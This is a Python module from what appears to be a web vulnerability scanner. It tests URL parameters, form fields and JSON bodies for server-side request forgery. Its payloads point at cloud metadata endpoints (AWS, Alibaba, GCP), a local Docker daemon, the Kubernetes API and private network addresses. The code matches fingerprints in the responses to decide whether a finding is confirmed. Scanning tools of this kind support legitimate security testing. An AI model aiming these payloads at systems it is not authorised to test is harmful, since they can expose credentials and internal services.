"""
SSRF (Server-Side Request Forgery) Tester Module for Nyxel.

Tests URL-taking parameters and form fields — the classic "import from URL",
"avatar from URL", "webhook", "fetch preview" style features — for server-side
request forgery: does the application make an outbound request to an
attacker-supplied URL, and can that URL be pointed at internal
infrastructure the attacker shouldn't otherwise be able to reach?

Honestly scoped, in the same spirit as distributed_attack_assessor.py and
breaking_point_analyzer.py in this codebase — SSRF detection has a real
confidence ceiling without an internet-reachable callback/collaborator
service, and this module reports findings at the confidence level they
actually support instead of dressing up a heuristic as a confirmed hit:

  1. CONFIRMED (High/Critical): the response body itself contains content
     that could only appear if the server actually fetched a cloud metadata
     endpoint or another recognizable internal service and reflected/proxied
     it back. This is direct, unambiguous proof — no external infrastructure
     needed.

  2. SUGGESTIVE (Low, explicitly labeled as needing manual confirmation):
     a response to an internal-looking target (127.0.0.1, RFC1918 ranges,
     169.254.169.254) that behaves measurably differently from a request to
     a bogus, definitely-unreachable external host. This can indicate the
     server made the request server-side, but plenty of apps just proxy any
     error identically regardless of target — treat this as "worth a human
     look", not a confirmed vulnerability.

  3. OUT-OF-BAND (config["ssrf_callback_url"]): if the operator supplies a
     URL from a collaborator/callback service they control (Burp
     Collaborator, interactsh, webhook.site, etc.), Nyxel injects it and logs
     that a probe was sent — Nyxel has no way to check that external
     service's inbox itself, so this is reported as "sent, check your
     callback service," never as a confirmed or denied finding.
"""

import sys
import os
import re
import time
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.base import BaseModule, discover_forms


# Parameter/field names commonly wired to a server-side outbound fetch.
SSRF_PARAM_NAMES = [
    "url", "uri", "path", "dest", "destination", "redirect", "callback",
    "webhook", "webhook_url", "feed", "feed_url", "src", "source", "target",
    "load", "avatar", "avatar_url", "image", "image_url", "img", "file",
    "file_url", "fetch", "proxy", "site", "domain", "host", "endpoint",
    "api_url", "import_url", "preview", "preview_url", "link", "reference",
    "remote", "data_url", "notify_url", "return_url",
]

# A short, highest-signal subset used ONLY for guessing params that don't
# already appear in the URL. The full SSRF_PARAM_NAMES x METADATA_PROBES
# product (36 x 5 = 180 requests) per crawled page, for names that may not
# even exist on the target, doesn't scale across a multi-page crawl —
# guessing is capped to the names most likely to actually be wired to a
# fetch, tested with a single fast metadata probe rather than all five.
GUESSED_PARAM_NAMES = ["url", "webhook", "callback", "src", "image_url", "file_url"]

# Cloud metadata endpoints whose response bodies have unmistakable,
# service-specific fingerprints — a hit here is a CONFIRMED finding, not a
# heuristic, because nothing else on the internet would produce this content.
METADATA_PROBES = [
    ("AWS/OpenStack IMDS", "http://169.254.169.254/latest/meta-data/",
     [r"ami-id", r"instance-id", r"iam/security-credentials", r"local-ipv4"]),
    ("Alibaba Cloud IMDS", "http://100.100.100.200/latest/meta-data/",
     [r"instance-id", r"region-id", r"hostname"]),
    ("Google Cloud IMDS (no metadata-flavor header)", "http://169.254.169.254/computeMetadata/v1/",
     [r"computeMetadata", r"project-id", r"instance"]),
    ("Docker daemon socket via localhost", "http://127.0.0.1:2375/containers/json",
     [r'"Id":', r'"Names":', r'"Image":']),
    ("Kubernetes API", "http://kubernetes.default.svc/api/",
     [r'"kind":\s*"APIVersions"', r'"versions"']),
]

# Internal targets used for the SUGGESTIVE timing/error-differential check.
INTERNAL_PROBES = [
    "http://127.0.0.1/",
    "http://127.0.0.1:22/",
    "http://127.0.0.1:6379/",
    "http://169.254.169.254/",
    "http://10.0.0.1/",
    "http://192.168.0.1/",
    "http://[::1]/",
]

BOGUS_EXTERNAL_HOST = "http://dbas-ssrf-probe-should-not-resolve.invalid/"


class SSRFTesterModule(BaseModule):
    """
    Module: SSRF Tester.
    Tests URL-taking parameters and form fields for server-side request
    forgery against cloud metadata endpoints and internal network targets.
    """

    def __init__(self, target: str, config: dict):
        super().__init__(target, config)
        self.req_timeout = self.config.get("ssrf_timeout", 6)
        self.callback_url = self.config.get("ssrf_callback_url", "")
        self.session = self.get_http_session()

    @property
    def display_name(self):
        return "SSRF Tester"

    def _check_metadata_reflection(self, response_text: str, payload_url: str = "",
                                    expected_service: str = None, expected_patterns: list = None):
        """
        Returns (service_name, matched_patterns) if the response body
        contains a cloud-metadata-specific fingerprint, else None.

        Guards against two real false-positive modes found during
        validation:

        1. When the app FAILS to reach an unroutable target (as
           169.254.169.254 usually is outside an actual cloud VM), many
           HTTP client libraries' connection-error messages echo the
           request URL verbatim — e.g. "Max retries exceeded with url:
           /computeMetadata/v1/ (Caused by...)". A bare keyword match
           against a URL PATH fragment embedded in an error message is not
           proof the server ever received real metadata content, so any
           match is discarded if the payload URL we sent is itself still
           present in the response (a genuine proxied response contains
           the fetched resource's OWN content, not the request URL that
           fetched it).

        2. Matching against every service's patterns regardless of which
           payload URL was actually sent lets an unrelated page turn into
           a "confirmed" hit for a service that was never even requested —
           e.g. sending only the AWS probe URL but flagging "Alibaba Cloud
           IMDS" because the word "hostname" happens to appear somewhere
           in the page's normal, static content (analytics snippets,
           cookie banners, etc. commonly contain it). `expected_service`/
           `expected_patterns` scope the check to the service whose URL
           this response actually came from, and a single generic word
           match is no longer enough — at least 2 of that service's
           fingerprint patterns must hit, since a lone keyword coincidence
           is far more likely than the response genuinely being cloud
           metadata content.
        """
        if payload_url:
            if payload_url in response_text:
                return None
            # requests' own connection-error messages echo just the URL
            # PATH, not the full scheme+host+path (confirmed empirically:
            # "Max retries exceeded with url: /computeMetadata/v1/ (Caused
            # by ConnectTimeoutError(...))") — the exact-URL check above
            # misses that shorter form, so also check the bare path.
            payload_path = urlparse(payload_url).path
            if payload_path and len(payload_path) > 1 and payload_path in response_text:
                return None
        text_lower = response_text.lower()

        if expected_patterns is not None:
            hits = [p for p in expected_patterns if re.search(p, text_lower, re.IGNORECASE)]
            required = min(2, len(expected_patterns))
            if len(hits) >= required:
                return expected_service, hits
            return None

        for service_name, _, patterns in METADATA_PROBES:
            hits = [p for p in patterns if re.search(p, text_lower, re.IGNORECASE)]
            required = min(2, len(patterns))
            if len(hits) >= required:
                return service_name, hits
        return None

    def _test_param_confirmed(self, base_url, param_name, params, probes=None):
        """Try each metadata-endpoint payload in this parameter; a reflected
        fingerprint is a CONFIRMED finding."""
        findings = []
        for service_name, payload_url, patterns in (probes if probes is not None else METADATA_PROBES):
            test_params = params.copy()
            test_params[param_name] = [payload_url]
            parsed = urlparse(base_url)
            test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))

            try:
                resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
            except requests.RequestException:
                continue

            hit = self._check_metadata_reflection(
                resp.text, payload_url, expected_service=service_name, expected_patterns=patterns
            )
            if hit:
                service_name_matched, patterns_matched = hit
                finding = {
                    "confidence": "confirmed",
                    "parameter": param_name,
                    "payload": payload_url,
                    "service": service_name_matched,
                    "matched_patterns": patterns_matched,
                    "url": test_url,
                }
                findings.append(finding)

                req_data = {"url": test_url, "method": "GET", "headers": dict(self.session.headers)}
                self.log_poc_event(
                    "SSRF_Confirmed", req_data,
                    f"SSRF in param '{param_name}' — response reflected {service_name_matched} "
                    f"metadata content (matched: {', '.join(patterns_matched)})",
                    severity="Critical"
                )
                break  # one confirmed hit per param is definitive
        return findings

    def _test_json_body_ssrf(self, url, method, example_body, string_fields):
        """
        Schema-aware SSRF against a JSON-RPC-style POST/PUT/PATCH body (see
        sqli_scanner.py's _test_json_body_injection for why this exists:
        this app's /api/*/v1/* RPC surface takes a typed JSON object, not
        URL/form params -- generic parameter guessing has no way to reach
        it, however thorough).

        Restricted to fields whose NAME actually looks SSRF-shaped
        (SSRF_PARAM_NAMES), unlike SQLi/XSS's "any string field" approach --
        injecting a cloud-metadata URL into a field like 'country' or
        'query' only produces a garbage value the handler will just reject
        or ignore; SSRF specifically needs the field to be used as a
        server-side fetch target, which is a NAME-based question, not
        something the schema's bare type:string tells you.
        """
        findings = []
        candidate_fields = [
            f for f in string_fields
            if any(name in f.lower() for name in SSRF_PARAM_NAMES)
        ]
        for field in candidate_fields:
            for service_name, payload_url, patterns in METADATA_PROBES:
                test_body = dict(example_body)
                test_body[field] = payload_url
                try:
                    resp = self.session.request(method, url, json=test_body, timeout=self.req_timeout, verify=False)
                except requests.RequestException:
                    continue
                hit = self._check_metadata_reflection(
                    resp.text, payload_url, expected_service=service_name, expected_patterns=patterns
                )
                if hit:
                    service_matched, patterns_matched = hit
                    finding = {
                        "confidence": "confirmed", "field": field,
                        "payload": payload_url, "service": service_matched,
                        "matched_patterns": patterns_matched, "url": url, "method": method,
                    }
                    findings.append(finding)
                    req_data = {
                        "url": url, "method": method,
                        "headers": {"Content-Type": "application/json"},
                        "data": test_body,
                    }
                    self.log_poc_event(
                        "SSRF_Confirmed", req_data,
                        f"SSRF in JSON body field '{field}' ({method} {url}) — response reflected "
                        f"{service_matched} metadata content (matched: {', '.join(patterns_matched)})",
                        severity="Critical"
                    )
                    break
        return findings

    def _test_param_suggestive(self, base_url, param_name, params):
        """Behavioral differential between a bogus external host and several
        internal targets. Explicitly labeled low-confidence."""
        findings = []
        parsed = urlparse(base_url)

        def _probe(url_value):
            test_params = params.copy()
            test_params[param_name] = [url_value]
            test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
            start = time.time()
            try:
                resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
                return resp.status_code, len(resp.text), time.time() - start, test_url
            except requests.RequestException:
                return None, 0, time.time() - start, test_url

        baseline_status, baseline_len, baseline_elapsed, _ = _probe(BOGUS_EXTERNAL_HOST)

        for internal_url in INTERNAL_PROBES:
            status, length, elapsed, test_url = _probe(internal_url)
            if status is None:
                continue
            # Suggestive signal: a materially different status/length/timing
            # profile than the guaranteed-unreachable baseline. This is NOT
            # proof — many apps handle every failed fetch identically — so it
            # is reported at Low severity with an explicit manual-review note.
            differs = (
                status != baseline_status
                or abs(length - baseline_len) > max(20, baseline_len * 0.2)
                or abs(elapsed - baseline_elapsed) > 1.5
            )
            if differs:
                finding = {
                    "confidence": "suggestive",
                    "parameter": param_name,
                    "payload": internal_url,
                    "baseline": {"status": baseline_status, "length": baseline_len, "elapsed_s": round(baseline_elapsed, 2)},
                    "observed": {"status": status, "length": length, "elapsed_s": round(elapsed, 2)},
                    "url": test_url,
                    "note": "Response profile differs from a guaranteed-unreachable external host — "
                            "worth manual verification, not a confirmed SSRF.",
                }
                findings.append(finding)
                req_data = {"url": test_url, "method": "GET", "headers": dict(self.session.headers)}
                self.log_poc_event(
                    "SSRF_Suggestive", req_data,
                    f"Param '{param_name}' behaves differently for internal target {internal_url} "
                    f"than for an unreachable external host (status {baseline_status}->{status}, "
                    f"len {baseline_len}->{length}, {round(baseline_elapsed,2)}s->{round(elapsed,2)}s) — "
                    f"manual verification recommended",
                    severity="Low"
                )
        return findings

    def _test_out_of_band(self, base_url, param_name, params):
        """Injects the operator-supplied callback URL and logs that a probe
        was sent. Nyxel cannot check the callback service's inbox itself."""
        if not self.callback_url:
            return []
        test_params = params.copy()
        test_params[param_name] = [self.callback_url]
        parsed = urlparse(base_url)
        test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
        try:
            self.session.get(test_url, timeout=self.req_timeout, verify=False)
        except requests.RequestException:
            pass
        return [{
            "confidence": "out_of_band_sent",
            "parameter": param_name,
            "payload": self.callback_url,
            "url": test_url,
            "note": "Probe sent to the configured callback URL. Nyxel cannot verify inbound hits on an "
                    "external callback service — check it directly for a request from this scan.",
        }]

    def _test_url_params(self, url):
        findings = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        candidate_params = [p for p in params if p.lower() in SSRF_PARAM_NAMES]
        # Also probe common SSRF param names even if absent from the URL —
        # mirrors open_redirect_checker's approach for the same reason: a
        # form-backed or JS-driven param won't show up in the raw query string.
        base_url_no_query = urlunparse(parsed._replace(query=""))

        for param_name in candidate_params:
            findings.extend(self._test_param_confirmed(url, param_name, params))
            findings.extend(self._test_param_suggestive(url, param_name, params))
            findings.extend(self._test_out_of_band(url, param_name, params))

        for param_name in GUESSED_PARAM_NAMES:
            if param_name in params:
                continue
            probe_params = {param_name: ["placeholder"]}
            findings.extend(self._test_param_confirmed(
                base_url_no_query, param_name, probe_params, probes=METADATA_PROBES[:1]
            ))

        return findings

    def _test_forms(self, url):
        findings = []
        forms = discover_forms(self.session, url, timeout=self.req_timeout)
        for form in forms:
            action, method, base_data = form["action"], form["method"], form["base_data"]
            ssrf_fields = [f for f in form["testable_fields"] if f.lower() in SSRF_PARAM_NAMES]
            for field in ssrf_fields:
                for service_name, payload_url, patterns in METADATA_PROBES:
                    form_data = base_data.copy()
                    form_data[field] = payload_url
                    try:
                        if method == "POST":
                            resp = self.session.post(action, data=form_data, timeout=self.req_timeout, verify=False)
                        else:
                            resp = self.session.get(action, params=form_data, timeout=self.req_timeout, verify=False)
                    except requests.RequestException:
                        continue
                    hit = self._check_metadata_reflection(
                        resp.text, payload_url, expected_service=service_name, expected_patterns=patterns
                    )
                    if hit:
                        service_matched, patterns_matched = hit
                        finding = {
                            "confidence": "confirmed",
                            "field": field, "payload": payload_url,
                            "service": service_matched, "matched_patterns": patterns_matched,
                            "url": action, "method": method,
                        }
                        findings.append(finding)
                        req_data = {"url": action, "method": method, "data": form_data}
                        self.log_poc_event(
                            "SSRF_Confirmed", req_data,
                            f"SSRF in {method} form field '{field}' at {action} — response reflected "
                            f"{service_matched} metadata content",
                            severity="Critical"
                        )
                        break
        return findings

    def run(self):
        print(f"    [SSRF Tester] Starting SSRF tests on {self.target}...")

        all_findings = []
        urls_to_scan = [self.target]
        json_body_targets = {}
        crawled_list = self.config.get("crawled_pages_list", [])
        for page in crawled_list:
            if isinstance(page, dict):
                url = page.get("url")
                if url and url not in urls_to_scan:
                    urls_to_scan.append(url)
                if url and page.get("json_body_example") and page.get("json_body_string_fields"):
                    json_body_targets[url] = {
                        "method": page.get("json_body_method", "POST"),
                        "example": page["json_body_example"],
                        "string_fields": page["json_body_string_fields"],
                    }

        print(f"    [SSRF Tester] Derived {len(urls_to_scan)} endpoint(s) for SSRF testing.")

        for url in urls_to_scan:
            all_findings.extend(self._test_url_params(url))
            all_findings.extend(self._test_forms(url))
            json_target = json_body_targets.get(url)
            if json_target:
                all_findings.extend(self._test_json_body_ssrf(
                    url, json_target["method"], json_target["example"], json_target["string_fields"]
                ))

        if json_body_targets:
            print(f"    [SSRF Tester] Tested {len(json_body_targets)} schema-discovered JSON request "
                  f"body endpoint(s) (OpenAPI-derived, not URL/form params).")

        confirmed = [f for f in all_findings if f["confidence"] == "confirmed"]
        suggestive = [f for f in all_findings if f["confidence"] == "suggestive"]
        oob_sent = [f for f in all_findings if f["confidence"] == "out_of_band_sent"]

        results = {
            "confirmed": confirmed,
            "suggestive": suggestive,
            "out_of_band_sent": oob_sent,
            "summary": "",
        }

        if confirmed:
            results["summary"] = f"Found {len(confirmed)} CONFIRMED SSRF vulnerability(ies)"
            if suggestive:
                results["summary"] += f", plus {len(suggestive)} suggestive signal(s) worth manual review"
            results["vulnerable"] = True
        elif suggestive:
            results["summary"] = (
                f"No confirmed SSRF, but {len(suggestive)} suggestive signal(s) found — "
                f"these need manual verification, not automated confirmation"
            )
            results["vulnerable"] = False
        else:
            results["summary"] = "No SSRF vulnerabilities detected"
            results["vulnerable"] = False

        self.session.close()
        self.results = results
        return self.results
